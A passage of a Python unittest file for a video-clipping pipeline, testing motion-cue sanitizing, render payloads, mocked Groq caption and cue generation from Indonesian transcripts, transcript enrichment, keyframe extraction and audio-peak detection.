                    _cue(template="custom_html", style="three_3d", data=payload)
                ]),
                [],
            )
        with patch.dict(os.environ, {"MOTION_ENABLE_THREEJS": "1"}):
            cues = agent_hook.sanitize_motion_cues([
                _cue(template="custom_html", style="three_3d", data=payload)
            ])
            self.assertEqual(len(cues), 1)
            self.assertEqual(cues[0]["style"], "three_3d")
            self.assertEqual(cues[0]["sfx"], "whoosh")

    def test_behind_head_requires_flag_and_mode_aware_start_guard(self):
        with patch.dict(os.environ, {"MOTION_ENABLE_BEHIND_HEAD": "0"}):
            cues = agent_hook.sanitize_motion_cues([
                _cue(id="bh", template="custom_html", mode="behind_head", start_offset=0.8,
                     duration=2.0, data={"html": "<div>3d</div>"})
            ])
            self.assertEqual(cues[0]["mode"], "overlay_card")
        with patch.dict(os.environ, {"MOTION_ENABLE_BEHIND_HEAD": "1"}):
            cues = agent_hook.sanitize_motion_cues([
                _cue(id="bh", template="custom_html", mode="behind_head", start_offset=0.8,
                     duration=2.0, data={"html": "<div>3d</div>"}),
                _cue(id="sp", template="custom_html", mode="overlay_card", start_offset=12.0,
                     duration=2.0, data={"html": "<div>sp</div>"}),
            ], 30.0)
            self.assertEqual(cues[0]["mode"], "behind_head")
            self.assertEqual(cues[0]["start_offset"], 0.8)
        cut_cues = agent_hook.sanitize_motion_cues([
            _cue(id="ct", template="custom_html", mode="cutaway", start_offset=1.0,
                 duration=3.0, data={"html": "<div>ct</div>"}),
        ], 30.0)
        self.assertEqual(len(cut_cues), 1)
        self.assertGreaterEqual(cut_cues[0]["start_offset"], 3.5)

    def test_pacing_max_two_consecutive_cutaways_and_style_diversity(self):
        with redirect_stdout(io.StringIO()) as buf:
            cues = agent_hook.sanitize_motion_cues([
                _cue(id="a", template="custom_html", mode="cutaway", start_offset=4.0, duration=2.5,
                     style="ink_motion", data={"html": "<div>a</div>"}),
                _cue(id="b", template="custom_html", mode="cutaway", start_offset=10.0, duration=2.5,
                     style="ink_motion", data={"html": "<div>b</div>"}),
                _cue(id="c", template="custom_html", mode="cutaway", start_offset=16.0, duration=2.5,
                     style="ink_motion", data={"html": "<div>c</div>"}),
            ], 40.0)
        self.assertEqual(cues[2]["mode"], "overlay_card")
        self.assertIn("Style diversity", buf.getvalue())

    def test_spatial_and_hide_bottom_fields_sanitized(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(id="s", template="custom_html", mode="overlay_card", start_offset=2.0, duration=3.0,
                 data={"html": "<div>s</div>"}, spatial_anchor={"x": 40, "y": 500, "side": "right"},
                 hide_bottom_caption=True, resolved_anchor={"x": 40, "y": 500, "width": 300, "height": 300})
        ])
        self.assertEqual(cues[0]["spatial_anchor"]["x"], 40.0)
        self.assertTrue(cues[0]["hide_bottom_caption"])
        self.assertEqual(cues[0]["resolved_anchor"]["width"], 300.0)

    def test_one_clip_preserves_multiple_illustration_styles(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(id="a", template="custom_html", start_offset=4.0, duration=4.0, style="clay_motion",
                 data={"html": "<svg><path d='M0 0'/></svg>"}),
            _cue(id="b", template="custom_html", start_offset=15.0, duration=4.0, style="ink_motion",
                 data={"html": "<svg><path d='M1 1'/></svg>"}),
            _cue(id="c", template="custom_html", start_offset=26.0, duration=4.0, style="origami",
                 data={"html": "<svg><path d='M2 2'/></svg>"}),
        ], 60.0)
        self.assertEqual([c["style"] for c in cues], ["clay_motion", "ink_motion", "origami"])


class SanitizeTelemetryTests(unittest.TestCase):
    """Dropped cues, template_id misuse and an all-rejected payload leave a log line."""

    def test_template_id_misuse_logs_a_summary(self):
        buffer = io.StringIO()
        with redirect_stdout(buffer):
            out = agent_hook.sanitize_motion_cues([
                _cue(id="bad", template="", template_id="kinetic_punch"),
            ])
        self.assertEqual(out, [])
        text = buffer.getvalue()
        self.assertIn("[motion-sanitize] Dropped 1/1", text)
        self.assertIn("invalid_template", text)
        self.assertIn("template_id", text)

    def test_overlap_drop_is_logged(self):
        buffer = io.StringIO()
        with redirect_stdout(buffer):
            out = agent_hook.sanitize_motion_cues([
                _cue(id="a", start_offset=8.0, duration=4.0),
                _cue(id="b", start_offset=10.0, duration=4.0),
            ])
        self.assertEqual(len(out), 1)
        self.assertIn("overlap_gap", buffer.getvalue())

    def test_submit_warns_when_every_cue_is_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            buffer = io.StringIO()
            with redirect_stdout(buffer):
                agent_hook.submit_agent_clips(tmp, [{
                    "start": 0.0,
                    "end": 40.0,
                    "title": "Clip",
                    "viral_hook_text": "Hook",
                    "motion_cues": [{"id": "bad", "template": "hologram", "start_offset": 8, "duration": 4}],
                }])
            with open(os.path.join(tmp, "agent_clips_override.json"), encoding="utf-8") as handle:
                payload = json.load(handle)
        self.assertNotIn("motion_cues", payload["shorts"][0])
        self.assertIn("All submitted motion_cues were rejected by sanitizer", buffer.getvalue())


class ExistingClipsRerunSyncTests(unittest.TestCase):
    """Re-run Phase 5 reads a newer agent_clips_override.json over old metadata."""

    @staticmethod
    def _write(path, shorts):
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as handle:
            json.dump({"shorts": shorts, "source_video": "source.mp4"}, handle)

    @staticmethod
    def _load_existing_clips_data():
        """Load just the sync helper from main.py without importing cv2/FastAPI."""
        import ast
        import glob as glob_module

        main_path = os.path.join(BACKEND_DIR, "main.py")
        with open(main_path, "r", encoding="utf-8") as handle:
            tree = ast.parse(handle.read(), filename=main_path)
        fn = next(
            node
            for node in tree.body
            if isinstance(node, ast.FunctionDef) and node.name == "_load_existing_clips_data"
        )
        namespace = {"os": os, "json": json, "glob": glob_module}
        exec(
            compile(ast.Module(body=[fn], type_ignores=[]), main_path, "exec"),
            namespace,
        )
        return namespace["_load_existing_clips_data"]

    def test_newer_override_shorts_replace_metadata_shorts(self):
        loader = self._load_existing_clips_data()

        with tempfile.TemporaryDirectory() as tmp:
            meta_path = os.path.join(tmp, "job1_metadata.json")
            override_path = os.path.join(tmp, "agent_clips_override.json")
            self._write(meta_path, [{"title": "old"}])
            self._write(override_path, [{"title": "new", "motion_cues": [{"id": "cue_1"}]}])
            os.utime(meta_path, (1000, 1000))
            os.utime(override_path, (2000, 2000))

            buffer = io.StringIO()
            with redirect_stdout(buffer):
                data, path, base_name = loader(tmp)

        self.assertEqual(data["shorts"][0]["title"], "new")
        self.assertEqual(path, meta_path)
        self.assertEqual(base_name, "job1")
        self.assertEqual(data["source_video"], "source.mp4")
        self.assertIn("Loaded newer agent_clips_override.json", buffer.getvalue())

    def test_newer_metadata_wins_over_older_override(self):
        loader = self._load_existing_clips_data()

        with tempfile.TemporaryDirectory() as tmp:
            meta_path = os.path.join(tmp, "job1_metadata.json")
            override_path = os.path.join(tmp, "agent_clips_override.json")
            self._write(meta_path, [{"title": "fresh"}])
            self._write(override_path, [{"title": "stale"}])
            os.utime(override_path, (1000, 1000))
            os.utime(meta_path, (2000, 2000))

            data, _, _ = loader(tmp)

        self.assertEqual(data["shorts"][0]["title"], "fresh")


class RenderPayloadTests(unittest.TestCase):
    """The render service only receives cues when motion graphics is enabled."""

    def test_every_remotion_renderer_accepts_motion_cues(self):
        import inspect

        from pipeline import dynamic_captions

        for name in (
            "render_multi_style",
            "render_cinematic",
            "render_beveled_cutout",
            "render_slime_drip",
            "render_neon_scribble",
        ):
            signature = inspect.signature(getattr(dynamic_captions, name))
            self.assertIn("motion_cues", signature.parameters, name)
            self.assertIsNone(signature.parameters["motion_cues"].default, name)

    def test_apply_motion_cues_respects_the_env_gate(self):
        from pipeline import dynamic_captions

        payload = {"props": {}}
        with patch.dict(os.environ, {"MOTION_GRAPHICS": "1"}):
            dynamic_captions._apply_motion_cues(payload, [_cue()])
        self.assertEqual(len(payload["props"]["motionCues"]), 1)

        gated = {"props": {}}
        with patch.dict(os.environ, {"MOTION_GRAPHICS": "0"}):
            dynamic_captions._apply_motion_cues(gated, [_cue()])
        self.assertNotIn("motionCues", gated["props"])

    def _render(self, motion_cues, motion_graphics="1"):
        from pipeline import dynamic_captions

        captured = {}

        class FakeResponse:
            def __init__(self, payload):
                self._payload = payload

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def read(self):
                return json.dumps(self._payload).encode()

        rendered_file = tempfile.NamedTemporaryFile(suffix=".mp4", delete=False)
        rendered_file.close()

        def fake_urlopen(request, timeout=None):
            url = getattr(request, "full_url", "") or ""
            if url.endswith("/render"):
                captured["body"] = json.loads(request.data.decode())
                return FakeResponse({"renderId": "r1"})
            return FakeResponse({"status": "done", "outputUrl": rendered_file.name})

        probe = subprocess.CompletedProcess(
            args=[], returncode=0,
            stdout=json.dumps({"streams": [{
                "width": 1080, "height": 1920, "avg_frame_rate": "30/1", "duration": "40"
            }]}),
        )
        plan = {"fontFamily": "Inter", "phrases": []}

        with patch.dict(os.environ, {"MOTION_GRAPHICS": motion_graphics}), \
                patch("subprocess.run", return_value=probe), \
                patch("urllib.request.urlopen", side_effect=fake_urlopen):
            with tempfile.TemporaryDirectory() as tmp:
                video = os.path.join(tmp, "job_clip_1.mp4")
                with open(video, "wb") as handle:
                    handle.write(b"0")
                dynamic_captions.render_multi_style(
                    video, plan, os.path.join(tmp, "out.mp4"), motion_cues=motion_cues
                )

        return captured["body"]

    def test_cues_reach_the_render_service_when_enabled(self):
        body = self._render([_cue()], motion_graphics="1")
        self.assertEqual(len(body["props"]["motionCues"]), 1)
        self.assertEqual(body["props"]["motionCues"][0]["template"], "stat_compare")

    def test_cues_are_dropped_when_motion_graphics_is_off(self):
        body = self._render([_cue()], motion_graphics="0")
        self.assertNotIn("motionCues", body["props"])


class Mode1AutoCueTests(unittest.TestCase):
    """Groq Mode 1 (auto_curate_hypit_clip) produces motion cues as well."""

    SEGMENTS = [
        {"start": 0.0, "end": 8.0, "text": "Banyak orang ngerasa fokus itu susah tapi solusinya gampang."},
        {"start": 8.0, "end": 20.0, "text": "Solusinya adalah pasang timer dua puluh lima menit tiap kerja."},
        {"start": 20.0, "end": 32.0, "text": "Habis itu breakdown tugas lu jadi langkah kecil yang nyata."},
    ]

    @staticmethod
    def _write_transcript(output_dir):
        payload = {
            "video_title": "Motion Cue Test",
            "target_clips": 1,
            "min_seconds": 20.0,
            "max_seconds": 30.0,
            "segments": Mode1AutoCueTests.SEGMENTS,
        }
        with open(os.path.join(output_dir, "agent_transcript_ready.json"), "w", encoding="utf-8") as handle:
            json.dump(payload, handle)

    def _curate(self, output_dir, captions):
        """Run the Mode 1 fallback with the Groq call mocked."""
        from hooks import watch_hook

        self._write_transcript(output_dir)
        with patch("services.marketing_campaign.generate_platform_captions_llm", return_value=captions) as groq:
            with patch.dict(os.environ, {"ENABLE_GROQ_MOTION_CUES": "1"}):
                watch_hook.auto_curate_hypit_clip(output_dir)

        with open(os.path.join(output_dir, "agent_clips_override.json"), encoding="utf-8") as handle:
            payload = json.load(handle)
        return payload, groq

    def test_valid_cue_from_groq_reaches_the_override(self):
        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
            "video_description_for_youtube": "Fokus kecil #Shorts",
            "video_description_for_tiktok": "Mulai dari timer",
            "video_description_for_instagram": "Breakdown tugas",
            "motion_cues": [{
                "template": "stat_compare",
                "mode": "cutaway",
                "start_offset": 9.0,
                "duration": 4.0,
                "anchor_phrase": "pasang timer dua puluh lima menit",
                "data": {"kicker": "FOKUS", "left_value": "25 menit", "right_value": "1 tugas"},
            }],
        }

        with tempfile.TemporaryDirectory() as tmp:
            payload, groq = self._curate(tmp, captions)

        clip = payload["shorts"][0]
        self.assertEqual(len(clip["motion_cues"]), 1)
        cue = clip["motion_cues"][0]
        self.assertEqual(cue["template"], "stat_compare")
        self.assertEqual(cue["mode"], "cutaway")
        self.assertEqual(cue["start_offset"], 9.0)
        self.assertEqual(cue["duration"], 4.0)
        self.assertEqual(cue["anchor_phrase"], "pasang timer dua puluh lima menit")
        self.assertEqual(cue["data"]["right_value"], "1 tugas")

        # The model got the clip-local clock, so it can place the cue.
        timeline = groq.call_args.kwargs["cue_timeline"]
        self.assertIn("[8.0-20.0]", timeline)
        self.assertTrue(groq.call_args.kwargs["motion_cues"])

    def test_broken_cues_are_dropped_and_the_clip_survives(self):
        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
            "motion_cues": [
                {"template": "hologram", "mode": "cutaway", "start_offset": 9.0, "duration": 4.0},
                {"template": "stat_compare", "mode": "cutaway", "start_offset": 12.0, "duration": 4.0},
                {"template": "stat_compare", "mode": "cutaway", "start_offset": 9.0, "duration": 4.0},
            ],
        }

        with tempfile.TemporaryDirectory() as tmp:
            payload, _ = self._curate(tmp, captions)

        clip = payload["shorts"][0]
        self.assertIn("start", clip)
        # Unknown template dropped, overlapping cue dropped, one survives.
        self.assertEqual(len(clip["motion_cues"]), 1)
        self.assertEqual(clip["motion_cues"][0]["start_offset"], 9.0)

    def test_a_cue_payload_that_is_not_a_list_is_ignored(self):
        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
            "motion_cues": "nope",
        }

        with tempfile.TemporaryDirectory() as tmp:
            payload, _ = self._curate(tmp, captions)

        clip = payload["shorts"][0]
        self.assertNotIn("motion_cues", clip)
        self.assertIn("start", clip)

    def test_env_flag_turns_the_cue_request_off(self):
        from hooks import watch_hook

        captions = {
            "viral_hook_text": "Fokus itu bisa dibiasain 💡",
            "video_title_for_youtube_short": "Timer 25 Menit #Shorts",
        }

        with tempfile.TemporaryDirectory() as tmp:
            self._write_transcript(tmp)
            with patch("services.marketing_campaign.generate_platform_captions_llm", return_value=captions) as groq:
                with patch.dict(os.environ, {"ENABLE_GROQ_MOTION_CUES": "0"}):
                    watch_hook.auto_curate_hypit_clip(tmp)

            with open(os.path.join(tmp, "agent_clips_override.json"), encoding="utf-8") as handle:
                payload = json.load(handle)

        self.assertFalse(groq.call_args.kwargs["motion_cues"])
        self.assertEqual(groq.call_args.kwargs["cue_timeline"], "")
        self.assertNotIn("motion_cues", payload["shorts"][0])

    def test_cue_timeline_uses_clip_relative_seconds(self):
        from hooks import watch_hook

        timeline = watch_hook.build_cue_timeline(
            [
                {"start": 100.0, "end": 108.0, "text": "Pertama"},
                {"start": 108.0, "end": 120.0, "text": "Kedua"},
                {"start": 500.0, "end": 520.0, "text": "Di luar klip"},
            ],
            100.0,
            120.0,
        )

        self.assertIn("[0.0-8.0] Pertama", timeline)
        self.assertIn("[8.0-20.0] Kedua", timeline)
        self.assertNotIn("Di luar klip", timeline)

    def test_cue_timeline_keeps_the_tail_of_a_dense_clip(self):
        from hooks import watch_hook

        segments = [
            {"start": float(i), "end": float(i + 1), "text": f"line{i}"}
            for i in range(20)
        ]
        timeline = watch_hook.build_cue_timeline(segments, 0.0, 20.0, limit=6)
        lines = timeline.splitlines()

        self.assertEqual(len(lines), 6)
        self.assertIn("line0", lines[0])
        self.assertIn("line19", lines[-1])


class GroqMotionCuePromptTests(unittest.TestCase):
    """The Groq call carries the cue contract and hands the cues back."""

    @staticmethod
    def _fake_client(groq_payload):
        captured = {}

        class FakeResponse:
            status_code = 200

            def json(self):
                return {"choices": [{"message": {"content": json.dumps(groq_payload)}}]}

        class FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def post(self, url, headers=None, json=None):
                captured["payload"] = json
                captured["headers"] = headers
                return FakeResponse()

        return FakeClient, captured

    def test_prompt_asks_for_cues_and_the_parser_returns_them(self):
        from services import marketing_campaign

        groq_payload = {
            "viral_hook_text": "Hook 🔥",
            "video_title_for_youtube_short": "Title #Shorts",
            "motion_cues": [{
                "template": "kinetic_punch",
                "mode": "cutaway",
                "start_offset": 9.0,
                "duration": 4.0,
                "anchor_phrase": "pasang timer",
            }],
        }
        fake_client, captured = self._fake_client(groq_payload)

        with patch.dict(os.environ, {"GROQ_API_KEY": "test-key"}), \
                patch("httpx.Client", fake_client):
            captions = marketing_campaign.generate_platform_captions_llm(
                "Title", "Hook", transcript_text="spoken text",
                motion_cues=True, cue_timeline="[0.0-8.0] Halo",
            )

        system_prompt = captured["payload"]["messages"][0]["content"]
        user_prompt = captured["payload"]["messages"][1]["content"]
        self.assertIn("motion_cues", system_prompt)
        self.assertIn("anchor_phrase", system_prompt)
        self.assertIn("stat_compare", system_prompt)
        self.assertIn("[0.0-8.0] Halo", user_prompt)
        self.assertEqual(captions["motion_cues"], groq_payload["motion_cues"])

    def test_cue_request_is_left_out_when_not_asked_for(self):
        from services import marketing_campaign

        fake_client, captured = self._fake_client({"viral_hook_text": "Hook 🔥"})

        with patch.dict(os.environ, {"GROQ_API_KEY": "test-key"}), \
                patch("httpx.Client", fake_client):
            marketing_campaign.generate_platform_captions_llm("Title", "Hook")

        system_prompt = captured["payload"]["messages"][0]["content"]
        self.assertNotIn("motion_cues", system_prompt)
        self.assertNotIn("anchor_phrase", system_prompt)

    def test_prompt_cue_count_scales_with_the_clip_length(self):
        from services import marketing_campaign

        fake_client, captured = self._fake_client({"viral_hook_text": "Hook 🔥"})

        for clip_duration, expected in ((90.0, "Return 1-6 cues"), (30.0, "Return 1-2 cues")):
            with patch.dict(os.environ, {"GROQ_API_KEY": "test-key"}), \
                    patch("httpx.Client", fake_client):
                marketing_campaign.generate_platform_captions_llm(
                    "Title", "Hook", motion_cues=True,
                    cue_timeline="[0.0-8.0] Halo", cue_clip_duration=clip_duration,
                )
            system_prompt = captured["payload"]["messages"][0]["content"]
            self.assertIn(expected, system_prompt)


class TranscriptContextEnrichmentTests(unittest.TestCase):
    """agent_transcript_ready.json v2: additive context, 100% backward compatible."""

    TRANSCRIPT = {
        "language": "id",
        "segments": [
            {
                "start": 235.68, "end": 244.88,
                "text": "Black Swan fenomena itu terjadi karena siapa?",
                "words": [
                    {"word": "Black", "start": 235.684, "end": 235.9},
                    {"word": "Swan", "start": 235.951, "end": 236.3},
                ],
            },
            {"start": 244.88, "end": 260.0, "text": "Pagi-pagi MSCI bikin kejutan."},
        ],
    }

    @staticmethod
    def _publish(output_dir, transcript=None, duration=120.0, env=None, **kwargs):
        """Publish into a temp OUTPUT_DIR so the pointer never lands in the repo."""
        overrides = {"OUTPUT_DIR": output_dir}
        overrides.update(env or {})
        with patch.dict(os.environ, overrides):
            path = agent_hook.publish_transcript_hook(
                output_dir,
                transcript if transcript is not None else TranscriptContextEnrichmentTests.TRANSCRIPT,
                duration,
                "Context Test",
                **kwargs,
            )
        with open(path, encoding="utf-8") as handle:
            return json.load(handle)

    def test_detected_language_comes_from_whisper_not_the_env(self):
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp, language="en")
        self.assertEqual(payload["detected_language"], "id")
        # The legacy key keeps the configured value so old consumers are untouched.
        self.assertEqual(payload["language"], "en")

    def test_detected_language_falls_back_to_the_configured_language(self):
        transcript = {"segments": [{"start": 0.0, "end": 4.0, "text": "Hello"}]}
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp, transcript, env={"WHISPER_LANGUAGE": "en"})
        self.assertEqual(payload["detected_language"], "en")
        self.assertEqual(payload["language"], "en")

    def test_job_settings_and_runtime_capabilities_follow_the_active_env(self):
        env = {
            "CAPTION_PRESET": "neon_scribble",
            "MOTION_GRAPHICS": "0",
            "MOTION_ILLUSTRATION_ONLY": "1",
            "AUTO_HOOK": "1",
            "AUTO_HOOK_STYLE": "bold",
            "SIDE_PUNCH": "yes",
            "OUTPUT_FORMAT": "vertical",
            "MOTION_ENABLE_THREEJS": "1",
            "ENABLE_SMART_SFX": "true",
            "BANG_MOTION_MAX_CUES": "4",
        }
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp, env=env)

        settings = payload["job_settings"]
        self.assertEqual(settings["caption_preset"], "neon_scribble")
        self.assertFalse(settings["motion_graphics"])
        self.assertTrue(settings["illustration_only"])
        self.assertTrue(settings["auto_hook"])
        self.assertEqual(settings["auto_hook_style"], "bold")
        self.assertTrue(settings["side_punch"])
        self.assertEqual(settings["output_format"], "vertical")
        self.assertTrue(settings["threejs_enabled"])

        capabilities = payload["runtime_capabilities"]
        self.assertEqual(
            capabilities["motion_styles"],
            ["ink_motion", "clay_motion", "origami", "three_3d"],
        )
        self.assertTrue(capabilities["smart_sfx_enabled"])
        self.assertEqual(capabilities["max_cues_per_clip"], 4)

    def test_three_3d_is_only_advertised_when_threejs_is_enabled(self):
        env = {"MOTION_ENABLE_THREEJS": "0", "ENABLE_SMART_SFX": "0", "BANG_MOTION_MAX_CUES": "auto"}
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp, env=env)

        self.assertFalse(payload["job_settings"]["threejs_enabled"])
        self.assertEqual(
            payload["runtime_capabilities"]["motion_styles"],
            ["ink_motion", "clay_motion", "origami"],
        )
        self.assertFalse(payload["runtime_capabilities"]["smart_sfx_enabled"])
        self.assertEqual(payload["runtime_capabilities"]["max_cues_per_clip"], "auto")

    def test_defaults_when_nothing_is_configured(self):
        env = {
            "CAPTION_PRESET": "",
            "AUTO_HOOK_STYLE": "",
            "OUTPUT_FORMAT": "",
            "BANG_MOTION_MAX_CUES": "",
            "MOTION_GRAPHICS": "",
        }
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp, env=env)
        self.assertEqual(payload["job_settings"]["caption_preset"], "kinetic")
        self.assertEqual(payload["job_settings"]["auto_hook_style"], "classic")
        self.assertEqual(payload["job_settings"]["output_format"], "auto")
        self.assertTrue(payload["job_settings"]["motion_graphics"])
        self.assertIsNone(payload["runtime_capabilities"]["max_cues_per_clip"])

    def test_compact_word_index_is_rounded_and_capped(self):
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp)

        first = payload["segments"][0]
        self.assertEqual(first["w"], [["Black", 235.68], ["Swan", 235.95]])
        # A segment without word timestamps keeps the old shape.
        self.assertNotIn("w", payload["segments"][1])

        dense = {"segments": [{
            "start": 0.0, "end": 60.0, "text": "dense",
            "words": [{"word": f"w{i}", "start": i * 0.1} for i in range(300)],
        }]}
        with tempfile.TemporaryDirectory() as tmp:
            capped = self._publish(tmp, dense)
        self.assertEqual(len(capped["segments"][0]["w"]), agent_hook.MAX_WORDS_PER_SEGMENT)

    def test_word_index_can_be_switched_off(self):
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp, env={"AGENT_HOOK_INCLUDE_WORDS": "0"})
        self.assertNotIn("w", payload["segments"][0])

    def test_legacy_payload_fields_are_untouched(self):
        transcript = {"segments": [{"start": 1.0, "end": 4.5, "text": "  Hook sentence  "}]}
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(
                tmp, transcript, 15.0,
                target_clips=3, min_seconds=60.0, max_seconds=90.0,
                topic_focus="AI News", curation_focus="hook", language="id",
            )
            with open(os.path.join(tmp, "latest_agent_hook.json"), encoding="utf-8") as handle:
                pointer = json.load(handle)

        for key in (
            "job_id", "video_title", "duration", "segment_count", "target_clips",
            "min_seconds", "max_seconds", "topic_focus", "curation_focus", "language",
            "timestamp", "transcript_file", "output_dir", "override_file", "segments",
        ):
            self.assertIn(key, payload)
        self.assertEqual(payload["segment_count"], 1)
        self.assertEqual(payload["target_clips"], 3)
        self.assertEqual(payload["min_seconds"], 60.0)
        self.assertEqual(payload["max_seconds"], 90.0)
        segment = payload["segments"][0]
        self.assertEqual(segment["start"], 1.0)
        self.assertEqual(segment["end"], 4.5)
        self.assertEqual(segment["text"], "Hook sentence")
        # The remote mirror reads the same payload through the pointer file.
        self.assertEqual(pointer["language"], "id")
        self.assertEqual(pointer["detected_language"], "id")
        self.assertIn("speaker_keyframes", pointer)

    def test_hypit_blueprint_from_env_json_and_from_the_job_folder(self):
        with tempfile.TemporaryDirectory() as tmp:
            from_env = self._publish(
                tmp,
                env={"HYPIT_BLUEPRINT": json.dumps(
                    {"archetype": "Problem & Solution", "payoff_window_sec": 29}
                )},
            )
            self.assertEqual(from_env["hypit_blueprint"]["archetype"], "Problem & Solution")
            self.assertEqual(from_env["hypit_blueprint"]["payoff_window_sec"], 29)

            with open(os.path.join(tmp, "hypit_blueprint.json"), "w", encoding="utf-8") as handle:
                json.dump({"archetype": "From File"}, handle)
            from_file = self._publish(tmp, env={"HYPIT_BLUEPRINT": ""})
            self.assertEqual(from_file["hypit_blueprint"]["archetype"], "From File")

    def test_a_missing_or_broken_blueprint_is_null(self):
        with tempfile.TemporaryDirectory() as tmp:
            missing = self._publish(tmp, env={"HYPIT_BLUEPRINT": ""})
            broken = self._publish(tmp, env={"HYPIT_BLUEPRINT": "{not json"})
        self.assertIsNone(missing["hypit_blueprint"])
        self.assertIsNone(broken["hypit_blueprint"])

    def test_video_meta_is_normalized_and_bounded(self):
        meta = agent_hook._normalize_video_meta({
            "channel": "Channel Name",
            "description": "  " + ("x" * 900) + "  ",
            "chapters": [
                {"start_time": 0.0, "end_time": 200.5, "title": "Opening & Isu MSCI"},
                {"title": "no start at all"},
            ],
        })
        self.assertEqual(meta["channel"], "Channel Name")
        self.assertEqual(len(meta["description_snippet"]), 500)
        self.assertEqual(meta["chapters"], [
            {"start": 0.0, "end": 200.5, "title": "Opening & Isu MSCI"},
        ])
        self.assertEqual(agent_hook._normalize_video_meta(None), {})

    def test_video_meta_reaches_the_payload(self):
        with tempfile.TemporaryDirectory() as tmp:
            payload = self._publish(tmp, video_meta={
                "uploader": "Gema Goeyardi",
                "description": "Pembahasan lengkap anomali IHSG turun 11%",
            })
        self.assertEqual(payload["video_meta"]["channel"], "Gema Goeyardi")
        self.assertIn("IHSG", payload["video_meta"]["description_snippet"])


class SpeakerKeyframeTests(unittest.TestCase):
    """Three lightweight frames, fail-open, never a pipeline failure."""

    def test_keyframes_fail_open_without_a_usable_video(self):
        with tempfile.TemporaryDirectory() as tmp:
            self.assertEqual(agent_hook._extract_speaker_keyframes(None, tmp, 120.0), [])
            self.assertEqual(
                agent_hook._extract_speaker_keyframes(os.path.join(tmp, "missing.mp4"), tmp, 120.0), []
            )
            video = os.path.join(tmp, "video.mp4")
            with open(video, "wb") as handle:
                handle.write(b"0")
            self.assertEqual(agent_hook._extract_speaker_keyframes(video, tmp, 0), [])
            self.assertEqual(agent_hook._extract_speaker_keyframes(video, tmp, "soon"), [])

    def test_a_broken_ffmpeg_never_breaks_the_pipeline(self):
        with tempfile.TemporaryDirectory() as tmp:
            video = os.path.join(tmp, "video.mp4")
            with open(video, "wb") as handle:
                handle.write(b"0")
            with patch("subprocess.run", side_effect=FileNotFoundError("ffmpeg")):
                self.assertEqual(agent_hook._extract_speaker_keyframes(video, tmp, 100.0), [])

    def test_three_frames_are_named_by_percentage_and_stay_small(self):
        captured = []

        def fake_run(cmd, **kwargs):
            captured.append((cmd, kwargs))
            target = cmd[-1]
            os.makedirs(os.path.dirname(target), exist_ok=True)
            with open(target, "wb") as handle:
                handle.write(b"jpeg")
            return subprocess.CompletedProcess(args=cmd, returncode=0)

        with tempfile.TemporaryDirectory() as tmp:
            video = os.path.join(tmp, "video.mp4")
            with open(video, "wb") as handle:
                handle.write(b"0")
            with patch("subprocess.run", side_effect=fake_run):
                frames = agent_hook._extract_speaker_keyframes(video, tmp, 100.0)

            self.assertEqual(frames, [
                "keyframes/frame_10pct.jpg",
                "keyframes/frame_35pct.jpg",
                "keyframes/frame_65pct.jpg",
            ])
            self.assertEqual(len(captured), 3)
            cmd, kwargs = captured[0]
            self.assertIn("scale=480:-2", cmd)
            self.assertIn("-q:v", cmd)
            self.assertEqual(cmd[cmd.index("-q:v") + 1], "5")
            self.assertEqual(kwargs.get("timeout"), agent_hook.KEYFRAME_TIMEOUT)
            self.assertEqual(cmd[cmd.index("-ss") + 1], "10.00")


class AudioPeakTests(unittest.TestCase):
    """RMS energy peaks: fail-open, top-15, no heavy dependency."""

    def test_audio_peaks_fail_open_without_media(self):
        self.assertEqual(agent_hook._extract_audio_peaks(None), [])
        self.assertEqual(agent_hook._extract_audio_peaks(os.path.join("no", "such", "file.mp4")), [])

    def test_audio_peaks_can_be_switched_off(self):
        with tempfile.TemporaryDirectory() as tmp:
            media = os.path.join(tmp, "audio.mp4")
            with open(media, "wb") as handle:
                handle.write(b"0")
            with patch.dict(os.environ, {"AGENT_HOOK_AUDIO_PEAKS": "0"}):
                self.assertEqual(agent_hook._extract_audio_peaks(media), [])

    def test_top_peaks_are_ranked_against_the_median_level(self):
        levels = [(float(t), -30.0) for t in range(0, 60)]
        levels += [(20.0, -12.0), (40.0, -20.0)]

        with tempfile.TemporaryDirectory() as tmp:
            media = os.path.join(tmp, "audio.mp4")
            with open(media, "wb") as handle:
                handle.write(b"0")
            with patch.object(agent_hook, "_ffmpeg_rms_levels", return_value=levels):
                peaks = agent_hook._extract_audio_peaks(media)

        self.assertEqual([peak["t"] for peak in peaks], [20.0, 40.0])
        self.assertEqual(peaks[0]["kind"], "climax_peak")
        self.assertAlmostEqual(peaks[0]["db_delta"], 18.0, places=2)
        self.assertEqual(peaks[1]["kind"], "emphasis_spike")

    def test_an_unreadable_track_yields_no_peaks(self):
        with tempfile.TemporaryDirectory() as tmp:
            media = os.path.join(tmp, "audio.mp4")
            with open(media, "wb") as handle:
                handle.write(b"0")
            with patch.object(agent_hook, "_ffmpeg_rms_levels", return_value=[]), \
                    patch.object(agent_hook, "_wave_rms_levels", return_value=[]):
                self.assertEqual(agent_hook._extract_audio_peaks(media), [])


class SpeakerLabelTests(unittest.TestCase):
    """Deterministic SPEAKER_0 / SPEAKER_1 turns without a diarization model."""

    SEGMENTS = [
        {"start": 0.0, "end": 4.0, "text": "Selamat datang di podcast ini."},
